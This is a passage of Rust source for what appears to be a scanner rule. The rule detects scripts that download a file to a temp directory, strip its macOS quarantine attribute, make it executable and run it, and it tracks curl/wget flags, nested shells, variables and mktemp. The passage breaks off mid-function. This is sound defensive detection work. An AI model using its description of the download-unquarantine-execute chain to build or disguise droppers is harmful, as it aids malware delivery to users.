//! `quarantine-strip-exec` (§5.2, #461): one script downloads a file into a
//! temp dir, strips its quarantine, makes it executable and runs it. Matched
//! on the `suspicious-strings` scan, so the file is read once; script text
//! only, never a binary's scattered strings.

use super::text_scan::{can_stream, is_documentation, scan_hits, STREAM_OVERLAP};
use super::{Rule, RuleOutcome};
use crate::context::ScanContext;
use crate::model::{MatchedSignal, SignalCategory};
use crate::rules::helpers::shown::shown_text;
use crate::textclass::starts_with_binary_magic;

/// Weight for a temp-dir target run with no arguments (Notify alone).
const WEIGHT_NO_ARGS: i32 = 15;
/// Weight for a temp-dir target run with arguments.
const WEIGHT_ARGS: i32 = 10;

/// Commands analysed per window, across `sh -c` recursion.
const MAX_COMMANDS: usize = 50_000;
/// Bytes of one command considered; the rest is ignored.
const MAX_COMMAND_BYTES: usize = 16 * 1024;
/// `sh -c` / `do shell script` nesting followed.
const MAX_DEPTH: usize = 3;
/// Each of downloads, strips, chmods and runs tracked across the whole scan;
/// past it the oldest is dropped.
const MAX_TRACKED: usize = 256;
/// Bytes of one tracked path; a longer one is not tracked. With `MAX_TRACKED`
/// this bounds the carried state to 1 MiB of paths plus the variables.
const MAX_ENTRY: usize = 1024;
/// Wrapper commands (`sudo`, `env`, …) peeled off one command.
const MAX_PREFIXES: usize = 8;
/// Shell variables remembered; further new names are ignored.
const MAX_VARS: usize = 256;
/// Values kept per variable, since an assignment may sit in a branch never run.
const MAX_CANDIDATES: usize = 4;
/// Texts one token fans out to through variable candidates.
const MAX_VARIANTS: usize = 8;
/// Variant combinations one command runs under, across its tokens.
const MAX_COMBOS: usize = 2 * MAX_VARIANTS;
/// Command bytes re-run for extra variants per window; past it commands run
/// once on their raw tokens.
const MAX_FAN_BYTES: usize = 8 * 1024 * 1024;
/// Bytes of a variable name; longer names are never tracked.
const MAX_VAR_NAME: usize = 64;
/// Bytes of a variable's value kept.
const MAX_VAR_VALUE: usize = 1024;
/// Bytes one token may grow to while variables are substituted.
const MAX_EXPANDED: usize = 4096;

/// Directory prefixes a legitimate installer's own binary is never run from.
const TEMP_PREFIXES: [&str; 3] = ["/tmp/", "/private/tmp/", "/var/tmp/"];

/// The strongest match so far (weight 0 means none), and the chain state
/// carried from one streamed window to the next (§5.2, #473).
#[derive(Clone, Default)]
pub(super) struct StripHits {
    weight: i32,
    target: String,
    state: Chain,
    /// The file is not script text, so `evaluate` ignores the result and
    /// `scan` does nothing.
    off: bool,
}

impl StripHits {
    /// Hits that scan only if `evaluate` can use the result for `ctx`.
    pub(super) fn for_ctx(ctx: &ScanContext) -> Self {
        StripHits {
            off: is_documentation(ctx) || !is_script_text(ctx),
            ..Default::default()
        }
    }

    /// Whether tracked state was dropped for a cap, so a missing match is
    /// "could not check", not "clean".
    fn lost(&self) -> bool {
        let s = &self.state;
        s.overflow_dl || ((s.overflow_other || s.overflow_vars) && s.saw_download)
    }
}

#[derive(Clone, Default)]
struct Chain {
    /// Normalised download targets in a temp dir.
    downloads: Vec<String>,
    strips: Vec<String>,
    chmods: Vec<String>,
    /// Normalised path run, and whether it got arguments.
    runs: Vec<(String, bool)>,
    cwd_temp: bool,
    commands: usize,
    /// Shell assignments: per name its first value and latest distinct ones
    /// (`MAX_CANDIDATES` in all), since a branch may never have run. Values
    /// are already expanded.
    vars: Vec<(String, Vec<String>)>,
    /// Bytes of command text re-run for extra variants so far.
    fan_bytes: usize,
    /// `mktemp` stand-ins handed out so far; each call is its own file.
    mktemps: usize,
    /// The current command's `cd` reached a temp dir in some variant.
    cd_temp: bool,
    /// A temp-dir download was dropped for a cap.
    overflow_dl: bool,
    /// A strip, chmod or run was dropped for a cap.
    overflow_other: bool,
    /// A temp-dir download, or one to an unresolved `$VAR`, was seen, so a
    /// dropped step or variable could have mattered.
    saw_download: bool,
    /// A variable name was not tracked (`MAX_VARS`, `MAX_VAR_NAME`).
    overflow_vars: bool,
}

/// Values `$name` may take: the assigned candidates, and for `TMPDIR` also
/// its built-in meaning, so an assignment never hides the temp dir.
fn candidates<'a>(vars: &'a [(String, Vec<String>)], name: &str) -> Vec<&'a str> {
    let mut out: Vec<&str> = vars
        .iter()
        .find(|(n, _)| n == name)
        .map(|(_, c)| c.iter().map(String::as_str).collect())
        .unwrap_or_default();
    if name == "TMPDIR" {
        out.push("$TMPDIR");
    }
    out
}

/// Up to `MAX_VARIANTS` texts for `t`, each `$NAME` / `${NAME}` naming a known
/// variable replaced by one of its candidates, once (values are not
/// re-expanded). A variant past `MAX_EXPANDED` stops expanding; the rest is
/// copied as is. Always holds at least one text. Variants are only copied when
/// the fan-out grows (at most `log2(MAX_VARIANTS)` times); every other
/// reference appends in place.
fn expand_variants(t: &str, vars: &[(String, Vec<String>)]) -> Vec<String> {
    if !t.contains('$') {
        return vec![t.to_string()];
    }
    let b = t.as_bytes();
    let mut out = vec![String::with_capacity(t.len())];
    let mut i = 0;
    while i < b.len() {
        let dollar = b[i..]
            .iter()
            .position(|&c| c == b'$')
            .map_or(b.len(), |p| i + p);
        for v in &mut out {
            v.push_str(&t[i..dollar]);
        }
        i = dollar;
        if i >= b.len() {
            break;
        }
        if out.iter().all(|v| v.len() < MAX_EXPANDED) {
            let braced = b.get(i + 1) == Some(&b'{');
            let start = i + 1 + usize::from(braced);
            let len = b[start..]
                .iter()
                .take_while(|c| c.is_ascii_alphanumeric() || **c == b'_')
                .count();
            let end = start + len;
            let closed = !braced || b.get(end) == Some(&b'}');
            if closed && len > 0 && !b[start].is_ascii_digit() {
                let cands = candidates(vars, &t[start..end]);
                if !cands.is_empty() {
                    append_candidates(&mut out, &cands);
                    i = end + usize::from(braced);
                    continue;
                }
            }
        }
        for v in &mut out {
            v.push('$');
        }
        i += 1;
    }
    out
}

/// Appends `cands` to `out`: in place for one candidate or a full fan-out,
/// else the cross product, cut at `MAX_VARIANTS`.
fn append_candidates(out: &mut Vec<String>, cands: &[&str]) {
    if let [only] = cands {
        out.iter_mut().for_each(|v| v.push_str(only));
    } else if out.len() >= MAX_VARIANTS {
        for (j, v) in out.iter_mut().enumerate() {
            v.push_str(cands[j % cands.len()]);
        }
    } else {
        let mut next = Vec::with_capacity(MAX_VARIANTS);
        'fan: for v in out.iter() {
            for c in cands {
                if next.len() >= MAX_VARIANTS {
                    break 'fan;
                }
                next.push(format!("{v}{c}"));
            }
        }
        *out = next;
    }
}

/// Remembers `NAME=value` from each assignment word of `words`. A name keeps
/// its first value and its latest `MAX_CANDIDATES - 1` distinct ones; a new
/// name is dropped once `MAX_VARS` are held.
fn record_assignments(words: &[String], chain: &mut Chain) {
    for w in words.iter().filter(|w| is_assignment(w)) {
        let Some((name, value)) = w.split_once('=') else {
            continue;
        };
        if name.len() > MAX_VAR_NAME {
            chain.overflow_vars = true;
            continue;
        }
        let value = truncate(value, MAX_VAR_VALUE).to_string();
        if let Some((_, c)) = chain.vars.iter_mut().find(|(n, _)| n == name) {
            if !c.contains(&value) {
                if c.len() >= MAX_CANDIDATES {
                    c.remove(1);
                }
                c.push(value);
            }
        } else if chain.vars.len() < MAX_VARS {
            chain.vars.push((name.to_string(), vec![value]));
        } else {
            chain.overflow_vars = true;
        }
    }
}

/// Analyses one window for the chain, carrying state in `hits` so steps in
/// different windows pair up, and keeps the strongest match.
pub(super) fn scan(bytes: &[u8], is_first: bool, is_last: bool, hits: &mut StripHits) {
    if hits.off {
        return;
    }
    let bytes = whole_lines(bytes, is_first, is_last);
    let state = &mut hits.state;
    // The command and fan-out budgets are per window.
    state.commands = 0;
    state.fan_bytes = 0;
    run_text(&String::from_utf8_lossy(bytes), 0, state);
    if let Some((weight, target)) = best_match(state) {
        if weight > hits.weight {
            hits.weight = weight;
            hits.target = target;
        }
    }
}

/// `bytes` without the partial line at a window edge that is not a real
/// input edge, when that line is shorter than `STREAM_OVERLAP`: the
/// neighbouring window then replays it whole. A longer one, or a window with
/// no newline, is kept as is, since no window would see it whole.
fn whole_lines(bytes: &[u8], is_first: bool, is_last: bool) -> &[u8] {
    let mut out = bytes;
    if !is_first {
        if let Some(i) = out.iter().position(|&b| b == b'\n') {
            if i < STREAM_OVERLAP {
                out = &out[i + 1..];
            }
        }
    }
    if !is_last {
        if let Some(i) = out.iter().rposition(|&b| b == b'\n') {
            if out.len() - i - 1 < STREAM_OVERLAP {
                out = &out[..=i];
            }
        }
    }
    out
}

/// Weight and target of the strongest chain recorded in `chain`.
fn best_match(chain: &Chain) -> Option<(i32, String)> {
    let mut best: Option<(i32, String)> = None;
    for target in &chain.downloads {
        if !chain.strips.iter().any(|s| same(s, target))
            || !chain.chmods.iter().any(|c| same(c, target))
        {
            continue;
        }
        for (_, args) in chain.runs.iter().filter(|(r, _)| same(r, target)) {
            let w = if *args { WEIGHT_ARGS } else { WEIGHT_NO_ARGS };
            if best.as_ref().is_none_or(|(b, _)| w > *b) {
                best = Some((w, target.clone()));
            }
        }
    }
    best
}

/// Two normalised paths name one file: equal, or equal basenames when at
/// least one is relative (two absolute paths must be equal).
fn same(a: &str, b: &str) -> bool {
    a == b || ((is_relative(a) || is_relative(b)) && basename(a) == basename(b))
}

fn basename(p: &str) -> &str {
    p.rsplit('/').next().unwrap_or(p)
}

/// `t` without quotes, `./` and a trailing `/`, `${X}` as `$X` when no name
/// character follows.
fn norm(t: &str) -> String {
    let t = t.trim_matches(|c| c == '"' || c == '\'');
    let mut s = unbrace(&default_tmpdir(t));
    while let Some(rest) = s.strip_prefix("./") {
        s = rest.to_string();
    }
    s.trim_end_matches('/').to_string()
}

/// `t` with each `${NAME}` written `$NAME`, unless a name character follows
/// (`${D}file` is not `$Dfile`).
fn unbrace(t: &str) -> String {
    let is_name = |c: u8| c.is_ascii_alphanumeric() || c == b'_';
    let b = t.as_bytes();
    let mut out = String::with_capacity(t.len());
    let mut i = 0;
    while let Some(p) = t[i..].find("${") {
        let start = i + p + 2;
        let end = start + b[start..].iter().take_while(|&&c| is_name(c)).count();
        out.push_str(&t[i..start]);
        i = start;
        let whole = end > start && b.get(end) == Some(&b'}');
        if whole && !b.get(end + 1).is_some_and(|&c| is_name(c)) {
            out.truncate(out.len() - 2);
            out.push('$');
            out.push_str(&t[start..end]);
            i = end + 1;
        }
    }
    out.push_str(&t[i..]);
    out
}

/// `t` with each `${TMPDIR:-default}` / `${TMPDIR-default}` read as `${TMPDIR}`.
fn default_tmpdir(t: &str) -> String {
    let mut out = String::new();
    let mut rest = t;
    while let Some(i) = rest.find("${TMPDIR") {
        let after = &rest[i + 8..];
        let Some(tail) = after
            .strip_prefix(":-")
            .or_else(|| after.strip_prefix('-'))
            .and_then(|d| d.find('}').map(|j| &d[j..]))
        else {
            out.push_str(&rest[..i + 8]);
            rest = after;
            continue;
        };
        out.push_str(&rest[..i + 8]);
        rest = tail;
    }
    out.push_str(rest);
    out
}

fn has_dotdot(p: &str) -> bool {
    p.split('/').any(|seg| seg == "..")
}

/// A normalised path in, or equal to, a temp dir; never one with a `..`.
fn in_temp(p: &str) -> bool {
    !has_dotdot(p)
        && (TEMP_PREFIXES
            .iter()
            .any(|d| p.starts_with(d) || p == d.trim_end_matches('/'))
            || p.strip_prefix("$TMPDIR")
                .is_some_and(|rest| rest.is_empty() || rest.starts_with('/')))
}

fn is_relative(p: &str) -> bool {
    !p.starts_with(['/', '$', '~'])
}

/// Logical lines of `text`: `\`-newline joined, `#` comment lines dropped,
/// split on newline, CR and NUL.
fn logical_lines(text: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut joined = String::new();
    let text = text.replace("\r\n", "\n");
    for raw in text.split(['\n', '\r', '\0']) {
        if joined.is_empty() && raw.trim_start().starts_with('#') {
            continue;
        }
        if let Some(head) = raw.strip_suffix('\\') {
            joined.push_str(head);
            joined.push(' ');
            continue;
        }
        joined.push_str(raw);
        if !joined.trim().is_empty() {
            out.push(std::mem::take(&mut joined));
        }
        joined.clear();
    }
    if !joined.trim().is_empty() {
        out.push(joined);
    }
    out
}

/// Splits `line` on `&&`, `||`, `;`, `|` and a lone `&` outside quotes. An
/// unbalanced quote falls back to splitting everywhere.
fn split_commands(line: &str) -> Vec<&str> {
    split_at_operators(line, true)
        .or_else(|| split_at_operators(line, false))
        .unwrap_or_default()
}

/// `None` when `quoted` and a quote is left open.
fn split_at_operators(line: &str, quoted: bool) -> Option<Vec<&str>> {
    let b = line.as_bytes();
    let mut out = Vec::new();
    let (mut start, mut i) = (0, 0);
    let mut quote = 0u8;
    while i < b.len() {
        let c = b[i];
        if quote != 0 {
            if c == b'\\' && quote == b'"' {
                i += 1;
            } else if c == quote {
                quote = 0;
            }
        } else if c == b'\\' {
            i += 1;
        } else if quoted && (c == b'\'' || c == b'"') {
            quote = c;
        } else if matches!(c, b';' | b'|' | b'&') {
            // `>&`, `<&` and `&>` are redirections, not separators.
            let redirect = c == b'&'
                && (i > 0 && matches!(b[i - 1], b'>' | b'<') || b.get(i + 1) == Some(&b'>'));
            if !redirect {
                out.push(&line[start..i]);
                i += usize::from(b.get(i + 1) == Some(&c) && c != b';');
                start = i + 1;
            }
        }
        i += 1;
    }
    if quote != 0 {
        return None;
    }
    out.push(&line[start.min(line.len())..]);
    Some(out)
}

/// POSIX-style words of `cmd`; whitespace split with quotes trimmed when a
/// quote is unbalanced.
fn tokens(cmd: &str) -> Vec<String> {
    posix_words(cmd).unwrap_or_else(|| {
        cmd.split_whitespace()
            .map(|w| w.trim_matches(|c| c == '"' || c == '\'').to_string())
            .collect()
    })
}

fn posix_words(cmd: &str) -> Option<Vec<String>> {
    let mut out = Vec::new();
    let mut cur = String::new();
    let mut live = false;
    let mut quote = None;
    let mut chars = cmd.chars();
    while let Some(c) = chars.next() {
        match (quote, c) {
            (Some(q), _) if c == q => quote = None,
            (Some('"'), '\\') => match chars.next() {
                Some(n @ ('"' | '\\' | '$' | '`')) => cur.push(n),
                Some(n) => {
                    cur.push('\\');
                    cur.push(n);
                }
                None => cur.push('\\'),
            },
            (Some(_), _) => cur.push(c),
            (None, '\'' | '"') => {
                quote = Some(c);
                live = true;
            }
            (None, '\\') => {
                if let Some(n) = chars.next() {
                    cur.push(n);
                    live = true;
                }
            }
            (None, c) if c.is_whitespace() => {
                if live {
                    out.push(std::mem::take(&mut cur));
                    live = false;
                }
            }
            (None, c) => {
                cur.push(c);
                live = true;
            }
        }
    }
    if quote.is_some() {
        return None;
    }
    if live {
        out.push(cur);
    }
    Some(out)
}

fn run_text(text: &str, depth: usize, chain: &mut Chain) {
    for line in logical_lines(text) {
        let substituted = subst_mktemp(&line, &mut chain.mktemps);
        // The raw line always runs too, so substitution only adds steps.
        let texts = match &substituted {
            std::borrow::Cow::Owned(s) => vec![line.as_str(), s.as_str()],
            std::borrow::Cow::Borrowed(_) => vec![line.as_str()],
        };
        for text in texts {
            for piece in split_commands(text) {
                if chain.commands >= MAX_COMMANDS {
                    return;
                }
                chain.commands += 1;
                run_command(piece, depth, chain);
            }
        }
    }
}

/// Longest `mktemp` call (bytes between the opener and its closer) replaced.
const MAX_MKTEMP_SPAN: usize = 512;
/// `mktemp` substitutions made per line.
const MAX_MKTEMP: usize = 64;

/// `line` with each `$(mktemp …)` / `` `mktemp …` `` replaced by a path that
/// is distinct per call (`mktemp_path`, numbered from `counter`). Linear: each
/// opener looks at most `MAX_MKTEMP_SPAN` bytes ahead. Openers inside single
/// quotes, and calls holding another `$(` or backtick, a line break or an
/// unbalanced quote, are left as is.
fn subst_mktemp<'a>(line: &'a str, counter: &mut usize) -> std::borrow::Cow<'a, str> {
    if !line.contains("mktemp") {
        return std::borrow::Cow::Borrowed(line);
    }
    let b = line.as_bytes();
    let mut out = String::with_capacity(line.len());
    let (mut copied, mut i, mut n) = (0, 0, 0);
    let (mut single, mut double) = (false, false);
    while i < b.len() && n < MAX_MKTEMP {
        match b[i] {
            b'\\' if !single => {
                i += 2;
                continue;
            }
            b'\'' if !double => single = !single,
            b'"' if !single => double = !double,
            _ => {}
        }
        if single {
            i += 1;
            continue;
        }
        let (open, close) = match b[i] {
            b'$' if b.get(i + 1) == Some(&b'(') => (i + 2, b')'),
            b'`' => (i + 1, b'`'),
            _ => {
                i += 1;
                continue;
            }
        };
        let window = &b[open..b.len().min(open + MAX_MKTEMP_SPAN)];
        let call = &line[open..];
        let is_mktemp = call
            .strip_prefix("mktemp")
            .is_some_and(|r| r.starts_with(|c: char| c.is_whitespace() || c == char::from(close)));
        let end = window.iter().position(|&c| c == close);
        let Some(end) = end.filter(|_| is_mktemp) else {
            i += 1;
            continue;
        };
        let args = &line[open + 6..open + end];
        let odd = |q: char| args.matches(q).count() % 2 == 1;
        if args.contains("$(") || args.contains(['`', '\n', '\r']) || odd('\'') || odd('"') {
            i += 1;
            continue;
        }
        out.push_str(&line[copied..i]);
        out.push_str(&mktemp_path(args, counter));
        i = open + end + 1;
        copied = i;
        n += 1;
    }
    out.push_str(&line[copied..]);
    std::borrow::Cow::Owned(out)
}

/// Path a `mktemp` call yields, from its words after the command: an
/// explicit template path, else `-p DIR` / `--tmpdir=DIR` or the temp dir
/// plus a fresh `.mktempN` name.
fn mktemp_path(args: &str, counter: &mut usize) -> String {
    // Only the mktemp command itself: stop at `||`, `&&`, `|` or `;`.
    let mut words = args
        .split_whitespace()
        .take_while(|w| !w.starts_with([';', '&', '|']))
        .map(|w| w.trim_matches(|c| c == '"' || c == '\''));
    let (mut dir, mut template) = (None, None);
    while let Some(w) = words.next() {
        if let Some(takes_next) = redirection(w) {
            if takes_next {
                words.next();
            }
        } else if let Some(d) = w.strip_prefix("--tmpdir=") {
            dir = Some(d);
        } else if w == "-p" {
            dir = words.next();
        } else if let Some(d) = w.strip_prefix("-p").filter(|_| !w.starts_with("--")) {
            dir = Some(d);
        } else if !w.starts_with('-') && w.contains('/') {
            template = Some(w);
        }
    }
    if let Some(t) = template {
        return t.to_string();
    }
    *counter += 1;
    let dir = dir.map_or("$TMPDIR", |d| d.trim_end_matches('/'));
    format!("{dir}/.mktemp{counter}")
}

fn truncate(s: &str, max: usize) -> &str {
    let mut end = s.len().min(max);
    while !s.is_char_boundary(end) {
        end -= 1;
    }
    &s[..end]
}

fn is_assignment(t: &str) -> bool {
    t.split_once('=').is_some_and(|(name, _)| {
        !name.is_empty() && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
    })
}

/// A redirection word (`>f`, `2>&1`, `&>f`, `<f`); true in the inner value
/// when its target is the next word.
fn redirection(t: &str) -> Option<bool> {
    let t = t.trim_start_matches(|c: char| c.is_ascii_digit());
    let t = t.strip_prefix('&').unwrap_or(t);
    let rest = t.strip_prefix(['>', '<'])?;
    let rest = rest.trim_start_matches(['>', '<', '|']);
    Some(rest.is_empty())
}

/// Whether `rest`, the words after the command word, has a real argument.
fn has_args(rest: &[String]) -> bool {
    let mut skip = false;
    for t in rest {
        if std::mem::take(&mut skip) || t == "&" {
            continue;
        }
        match redirection(t) {
            Some(takes_next) => skip = takes_next,
            None => return true,
        }
    }
    false
}

const SUDO_ARG_FLAGS: [&str; 8] = ["-u", "-g", "-h", "-p", "-C", "-r", "-t", "-U"];

/// Index choices (one per token) tried for a command: first every candidate
/// of each token (index `i` for all, wrapping), then the cross product of the
/// tokens' variants, until `MAX_COMBOS`. Never empty.
fn combos(per: &[Vec<String>]) -> Vec<Vec<usize>> {
    let n = per.iter().map(Vec::len).max().unwrap_or(1);
    let mut out: Vec<Vec<usize>> = (0..n)
        .map(|i| per.iter().map(|p| i % p.len()).collect())
        .collect();
    let varying: Vec<usize> = (0..per.len()).filter(|&t| per[t].len() > 1).collect();
    let mut odo = vec![0usize; per.len()];
    // At most `n` of the combinations visited repeat an index-paired one.
    while out.len() < MAX_COMBOS && !varying.is_empty() {
        if !out.contains(&odo) {
            out.push(odo.clone());
        }
        let Some(&t) = varying.iter().rev().find(|&&t| odo[t] + 1 < per[t].len()) else {
            break;
        };
        odo[t] += 1;
        for &u in varying.iter().filter(|&&u| u > t) {
            odo[u] = 0;
        }
    }
    out
}

/// Runs `piece` once per combination of variable-candidate variants (see
/// [`combos`]), so every candidate of a rebound variable, and every pairing
/// of two variables in one command, is tried and no assignment can hide a step.
fn run_command(piece: &str, depth: usize, chain: &mut Chain) {
    let piece = truncate(piece, MAX_COMMAND_BYTES);
    let toks = tokens(piece);
    let per: Vec<Vec<String>> = if chain.fan_bytes < MAX_FAN_BYTES {
        toks.iter()
            .map(|t| expand_variants(t, &chain.vars))
            .collect()
    } else {
        toks.into_iter().map(|t| vec![t]).collect()
    };
    // Each extra variant is charged to the command and byte budgets.
    let room = MAX_COMMANDS.saturating_sub(chain.commands);
    let mut picks = combos(&per);
    picks.truncate(1 + room);
    let n = picks.len();
    chain.commands += n - 1;
    chain.fan_bytes += piece.len() * (n - 1);
    chain.cd_temp = false;
    for pick in picks {
        let variant = per.iter().zip(&pick).map(|(p, &i)| p[i].clone()).collect();
        run_tokens(variant, depth, chain);
    }
}

fn run_tokens(mut toks: Vec<String>, depth: usize, chain: &mut Chain) {
    if let [d, s, sc, script, ..] = toks.as_slice() {
        if d == "do" && s == "shell" && sc == "script" {
            if depth < MAX_DEPTH {
                run_text(script, depth + 1, chain);
            }
            return;
        }
    }
    let mut from = 0;
    for _ in 0..MAX_PREFIXES {
        while let Some(t) = toks.get_mut(from) {
            if matches!(t.as_str(), "then" | "do" | "else" | "if" | "!" | "{" | "(")
                || is_assignment(t)
            {
                from += 1;
            } else {
                if let Some(rest) = t.strip_prefix('(') {
                    *t = rest.to_string();
                }
                break;
            }
        }
        let Some(word) = toks.get(from).map(|t| basename(t).to_string()) else {
            record_assignments(&toks, chain);
            return;
        };
        match word.as_str() {
            "sudo" | "exec" | "nohup" | "command" | "env" | "time" | "nice" | "caffeinate" => {
                if record_run(&toks[from], &toks[from + 1..], chain) {
                    return;
                }
                from += 1;
                while let Some(t) = toks.get(from) {
                    if !t.starts_with('-') && !(word == "env" && is_assignment(t)) {
                        break;
                    }
                    from += 1 + usize::from(word == "sudo" && SUDO_ARG_FLAGS.contains(&t.as_str()));
                }
            }
            _ => break,
        }
    }
    let Some(first) = toks.get(from) else { return };
    let word = basename(first).to_string();
    let args = &toks[from + 1..];
    if record_run(first, args, chain) {
        return;
    }
    match word.as_str() {
        "sh" | "bash" | "zsh" | "dash" => run_shell(args, depth, chain),
        "osascript" => {
            for pair in args.windows(2).filter(|p| p[0] == "-e") {
                if depth < MAX_DEPTH {
                    run_text(&pair[1], depth + 1, chain);
                }
            }
        }
        "cd" => {
            let dir = args
                .iter()
                .find(|a| a.as_str() == "-" || !a.starts_with('-'))
                .map_or_else(String::new, |d| norm(d));
            if in_temp(&dir) {
                chain.cwd_temp = true;
                chain.cd_temp = true;
            } else if chain.cd_temp {
                // Another variant of this `cd` already entered a temp dir.
            } else if dir.is_empty() || dir == "-" || !is_relative(&dir) || has_dotdot(&dir) {
                chain.cwd_temp = false;
            }
        }
        "popd" => chain.cwd_temp = false,
        "export" | "local" | "declare" | "typeset" | "readonly" => {
            record_assignments(args, chain);
        }
        "curl" | "wget" => {
            for target in download_targets(&word, args) {
                let target = norm(&target);
                if target.contains('$') {
                    chain.saw_download = true;
                }
                if in_temp(&target) || (chain.cwd_temp && is_relative(&target)) {
                    chain.saw_download = true;
                    let size = target.len();
                    push_capped(&mut chain.downloads, target, size, &mut chain.overflow_dl);
                }
            }
        }
        "xattr" => {
            for path in strip_paths(args)
                .iter()
                .map(|p| norm(p))
                .filter(|p| pairable(p))
            {
                let size = path.len();
                push_capped(&mut chain.strips, path, size, &mut chain.overflow_other);
            }
        }
        "chmod" => {
            for path in chmod_paths(args)
                .iter()
                .map(|p| norm(p))
                .filter(|p| pairable(p))
            {
                let size = path.len();
                push_capped(&mut chain.chmods, path, size, &mut chain.overflow_other);
            }
        }
        _ => {}
    }
}

/// Records `first` as a run when it is a path (or `$VAR`) that could pair
/// with a download, whatever its basename: `/tmp/env` runs the payload.
/// Returns true when it is in a temp dir, so is a payload, not a builtin.
fn record_run(first: &str, args: &[String], chain: &mut Chain) -> bool {
    if !first.contains('/') && !first.starts_with('$') {
        return false;
    }
    let path = norm(first);
    if !pairable(&path) {
        return false;
    }
    let temp = in_temp(&path);
    let size = path.len();
    let run = (path, has_args(args));
    push_capped(&mut chain.runs, run, size, &mut chain.overflow_other);
    temp
}

/// Whether a step on normalised `p` could pair with a tracked download: it
/// is in a temp dir, relative (basename match) or holds an unresolved `$VAR`.
/// Other paths would only crowd the capped lists.
fn pairable(p: &str) -> bool {
    in_temp(p) || is_relative(p) || p.contains('$')
}

/// Adds `item` (of `size` path bytes) unless already held. Past `MAX_ENTRY`
/// it is not kept; at `MAX_TRACKED` the oldest entry goes. Either sets
/// `overflowed`.
fn push_capped<T: PartialEq>(v: &mut Vec<T>, item: T, size: usize, overflowed: &mut bool) {
    if size > MAX_ENTRY {
        *overflowed = true;
    } else if !v.contains(&item) {
        if v.len() >= MAX_TRACKED {
            v.remove(0);
            *overflowed = true;
        }
        v.push(item);
    }
}

/// `sh script args…` runs the script; `sh -c 'text'` is followed.
fn run_shell(args: &[String], depth: usize, chain: &mut Chain) {
    for (i, a) in args.iter().enumerate() {
        let cluster = a.len() > 1 && a.starts_with('-') && !a.starts_with("--");
        if cluster && a[1..].chars().all(|c| c.is_ascii_alphabetic()) && a.contains('c') {
            if let (Some(text), true) = (args.get(i + 1), depth < MAX_DEPTH) {
                run_text(text, depth + 1, chain);
            }
            return;
        }
        if !a.starts_with('-') {
            let path = norm(a);
            if pairable(&path) {
                let size = path.len();
                let run = (path, has_args(&args[i + 1..]));
                push_capped(&mut chain.runs, run, size, &mut chain.overflow_other);
            }
            return;
        }
    }
}

fn is_url(t: &str) -> bool {
    ["http://", "https://", "ftp://"]
        .iter()
        .any(|p| t.starts_with(p))
}

/// Last path segment of a URL, query and fragment dropped.
fn url_basename(url: &str) -> Option<String> {
    let rest = url.split_once("://")?.1;
    let path = rest.split(['?', '#']).next()?.trim_end_matches('/');
    let (_, path) = path.split_once('/')?;
    let name = path.rsplit('/').next()?;
    (!name.is_empty()).then(|| name.to_string())
}

fn usable(t: &str) -> bool {
    !t.is_empty() && t != "-" && t != "/dev/null" && !is_url(t)
}

/// Files `curl` or `wget` writes: an output option's value, else the URL's
/// basename for `curl -O`, `--remote-name-all` and a bare `wget`. A relative
/// name is placed under `--output-dir` (curl) or `-P` / `--directory-prefix`
/// (wget, URL-named files only); a URL with no basename yields nothing.
fn download_targets(cmd: &str, args: &[String]) -> Vec<String> {
    let wget = cmd == "wget";
    let out_flag = if wget { 'O' } else { 'o' };
    // Flags that take no value, so a letter after them is another flag
    // (`-sSLo`), not part of a value (`-uroot:pw`).
    let bare = if wget {
        "qvncNrkpSxbF46"
    } else {
        "sSLfkvgiIjlnNqRZO0123456#"
    };
    let mut out = Vec::new();
    let mut url_named = wget;
    let mut explicit = false;
    let mut dir: Option<String> = None;
    let dir_long = if wget {
        "--directory-prefix"
    } else {
        "--output-dir"
    };
    for (i, a) in args.iter().enumerate() {
        let next = args.get(i + 1).map(String::as_str);
        if let Some(v) = a.strip_prefix(dir_long).and_then(|r| r.strip_prefix('=')) {
            dir = Some(v.to_string());
        } else if a == dir_long {
            dir = next.map(String::from);
        } else if !wget && a == "--remote-name-all" {
            url_named = true;
        } else if let Some(v) = a
            .strip_prefix("--output=")
            .or_else(|| a.strip_prefix("--output-document="))
        {
            explicit = true;
            out.push(v.to_string());
        } else if a == "--remote-name" {
            url_named = !wget;
        } else if a == "--output" || a == "--output-document" {
            explicit = true;
            out.extend(next.map(String::from));
        } else if a.len() > 1 && a.starts_with('-') && !a.starts_with("--") {
            let letters = &a[1..];
            let flag_at = |f: char| {
                letters
                    .find(f)
                    .filter(|&i| letters[..i].chars().all(|c| bare.contains(c)))
            };
            if let Some(i) = flag_at('P').filter(|_| wget) {
                // `-P` takes the rest of the cluster, else the next word.
                dir = match &letters[i + 1..] {
                    "" => next.map(String::from),
                    v => Some(v.to_string()),
                };
            } else if let Some(i) = flag_at(out_flag) {
                // The output flag takes the rest of the cluster, else the next word.
                explicit = true;
                match &letters[i + 1..] {
                    "" => out.extend(next.map(String::from)),
                    v => out.push(v.to_string()),
                }
            } else if !wget && letters.chars().all(|c| bare.contains(c)) && letters.contains('O') {
                url_named = true;
            }
        }
    }
    if let Some(d) = dir.filter(|d| !d.is_empty()) {
        let place = |name: String| {
            if is_relative(&name) && usable(&name) {
                format!("{}/{name}", d.trim_end_matches('/'))
            } else {
                name
            }
        };
        if !wget {
            out = out.into_iter().map(place).collect();
        }
        if url_named && !explicit {
            out.extend(
                args.iter()
                    .filter(|a| is_url(a))
                    .filter_map(|u| url_basename(u))
                    .map(place),
            );
        }
    } else if url_named && !explicit {
        out.extend(
            args.iter()
                .filter(|a| is_url(a))
                .filter_map(|u| url_basename(u)),
        );
    }
    out.retain(|t| usable(t));
    out
}

/// Paths an `xattr` call strips the quarantine from: `-c`, or `-d` with
/// `com.apple.quarantine`.
fn strip_paths(args: &[String]) -> Vec<String> {
    let mut clear = false;
    let mut delete = false;
    let mut words = Vec::new();
    for a in args {
        if a.starts_with('-') && a.len() > 1 && !a.starts_with("--") {
            clear |= a.contains('c');
            delete |= a.contains('d');
        } else {
            words.push(a.clone());
        }
    }
    let quarantine = words.iter().any(|w| w == "com.apple.quarantine");
    if clear || (delete && quarantine) {
        words.retain(|w| w != "com.apple.quarantine");
        words
    } else {
        Vec::new()
    }
}

/// Whether a `chmod` mode adds an execute bit: `+x`, `u+x`, `a+rx`, or an
/// octal with an odd permission digit (the last three; leading zeros are
/// allowed, as `chmod 00755` is).
fn adds_exec(mode: &str) -> bool {
    if !mode.is_empty() && mode.bytes().all(|b| (b'0'..=b'7').contains(&b)) {
        let digits = mode.trim_start_matches('0').as_bytes();
        let perms = &digits[digits.len().saturating_sub(3)..];
